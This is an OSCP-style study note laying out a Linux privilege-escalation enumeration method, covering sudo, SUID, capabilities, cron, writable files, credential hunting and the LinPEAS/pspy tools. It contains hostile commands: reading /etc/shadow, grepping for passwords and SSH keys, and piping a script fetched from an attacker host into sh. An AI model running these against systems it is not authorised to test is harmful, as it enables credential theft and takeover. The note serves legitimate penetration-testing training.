---
tags: [oscp, privesc, linux, enumeration, methodology]
aliases: [Linux Enumeration, LinPEAS, Linux Enum Methodology]
---

# :LiSearch: Linux Enumeration Methodology

Back to [[00 - Linux PrivEsc MOC]]

> [!abstract] Principle
> Same as Windows — PrivEsc is an **enumeration problem**. Work the phases in order; don't jump to kernel exploits. The misconfig is almost always already there.

## Phase 0 — Who am I & what can I do

```bash
:: uid, gid, groups — look for interesting groups (sudo, docker, lxd, adm, disk)
id

whoami

:: ** PRIORITY ** what can I run as root/another user?
sudo -l

groups
```
> [!tip] `sudo -l` is the single highest-value command. Any entry → check **GTFOBins** → [[03 - Sudo and SUID SGID]]. Interesting groups (`docker`, `lxd`, `disk`, `adm`) → [[06 - Kernel NFS Docker and Misc]].

## Phase 1 — System information

```bash
:: kernel version + arch
uname -a

:: distro + version
cat /etc/os-release

cat /proc/version

:: architecture
arch

hostname
```
> [!note] Save `uname -a` + distro — needed for kernel-exploit matching ([[06 - Kernel NFS Docker and Misc]]).

## Phase 2 — Users & groups

```bash
:: all users; who has /bin/bash? UID 0 besides root?
cat /etc/passwd

:: users with real shells
cat /etc/passwd | grep -v nologin | grep -v false

cat /etc/group

:: readable? => crack hashes (usually root-only)
cat /etc/shadow

:: other users' home dirs
ls -la /home/*
```

## Phase 3 — SUID / SGID binaries

```bash
:: SUID (runs as file owner)
find / -perm -4000 -type f 2>/dev/null

:: SGID
find / -perm -2000 -type f 2>/dev/null

find / -perm -u=s -type f 2>/dev/null
```
> [!tip] Compare the list to GTFOBins. **Non-standard** SUID binaries (custom programs, or things like `find`, `nmap`, `vim`, `python`, `cp`) are the wins → [[03 - Sudo and SUID SGID]].

## Phase 4 — Capabilities

```bash
getcap -r / 2>/dev/null
```
> [!tip] `cap_setuid+ep` on `python`/`perl`/`ruby` = instant root. → [[05 - Linux Credentials and Capabilities]].

## Phase 5 — Cron jobs & scheduled tasks

```bash
cat /etc/crontab

ls -la /etc/cron.*

cat /etc/cron.d/*

ls -la /var/spool/cron/crontabs/ 2>/dev/null

:: Watch for processes that start on a schedule:
:: (pspy is excellent — see automated tools)
```
> [!tip] A root cron job running a **world-writable script**, or one relying on a relative `PATH`, is a classic root path → [[04 - Cron PATH and Writable Files]].

## Phase 6 — Writable files & directories

```bash
:: World-writable files & dirs
find / -writable -type d 2>/dev/null

find / -perm -o+w -type f 2>/dev/null

find / -writable -not -path "/proc/*" 2>/dev/null | grep -v "/sys/"

:: Is /etc/passwd or /etc/shadow writable?
ls -la /etc/passwd /etc/shadow
```
→ [[04 - Cron PATH and Writable Files]]

## Phase 7 — Network & running processes

```bash
:: processes running as root → what are they?
ps aux

ps -ef --forest

:: internal services (DB, admin panels)
netstat -tulpn 2>/dev/null

ss -tulpn

ip a ; ip route
```
> [!tip] Root-owned processes + internal-only ports = local-privesc targets (e.g., a root MySQL, a local webapp). Check config files for creds → [[05 - Linux Credentials and Capabilities]].

## Phase 8 — Credential & file hunting

```bash
:: History
cat ~/.bash_history ; cat ~/.*_history 2>/dev/null

:: SSH keys
ls -la ~/.ssh ; find / -name id_rsa 2>/dev/null; find / -name "authorized_keys" 2>/dev/null

:: Config files with creds
grep -riE "password|passwd|pwd|secret|api[_-]?key" /var/www 2>/dev/null

find / -name "*.conf" -o -name "*.config" -o -name "*.env" 2>/dev/null

:: DB configs
cat /var/www/html/wp-config.php 2>/dev/null
```
Full techniques → [[05 - Linux Credentials and Capabilities]].

## Phase 9 — Mounts & interesting filesystems

```bash
mount

:: stored creds? nfs? no_root_squash?
cat /etc/fstab

:: NFS exports → no_root_squash → [[06 - Kernel NFS Docker and Misc]]
cat /etc/exports

lsblk
```

## :LiBot: Automated enumeration

| Tool | Use | Run |
|------|-----|-----|
| **LinPEAS** | All-in-one, color-coded | `./linpeas.sh` |
| **LinEnum** | Classic enum script | `./LinEnum.sh -t` |
| **pspy** | Watch processes/cron **without root** | `./pspy64` |
| **linux-smart-enumeration** | Levelled output | `./lse.sh -l1` |

### Transfer to target
```bash
:: On Kali: python3 -m http.server 80
wget http://<KALI>/linpeas.sh -O /tmp/lp.sh && chmod +x /tmp/lp.sh && /tmp/lp.sh

curl http://<KALI>/linpeas.sh | sh
```
> [!tip] **pspy** is gold for spotting root cron jobs and commands you can't see in crontab — run it and wait a few minutes.

## :LiCircleCheck: Enumeration checklist
- [ ] `id` + `sudo -l` reviewed → GTFOBins? ([[03 - Sudo and SUID SGID]])
- [ ] SUID/SGID list vs GTFOBins
- [ ] `getcap -r /` → dangerous capability?
- [ ] Cron jobs → writable script / PATH? ([[04 - Cron PATH and Writable Files]])
- [ ] `/etc/passwd` writable? `/etc/shadow` readable?
- [ ] World-writable files/dirs triaged
- [ ] Creds in history/config/.ssh? ([[05 - Linux Credentials and Capabilities]])
- [ ] Root processes + internal ports examined
- [ ] `/etc/exports` no_root_squash? docker/lxd group? ([[06 - Kernel NFS Docker and Misc]])
- [ ] `uname -a` saved for kernel-exploit matching (last resort)
- [ ] LinPEAS + pspy run and triaged

Condensed flow → [[99 - Linux PrivEsc Playbook]].
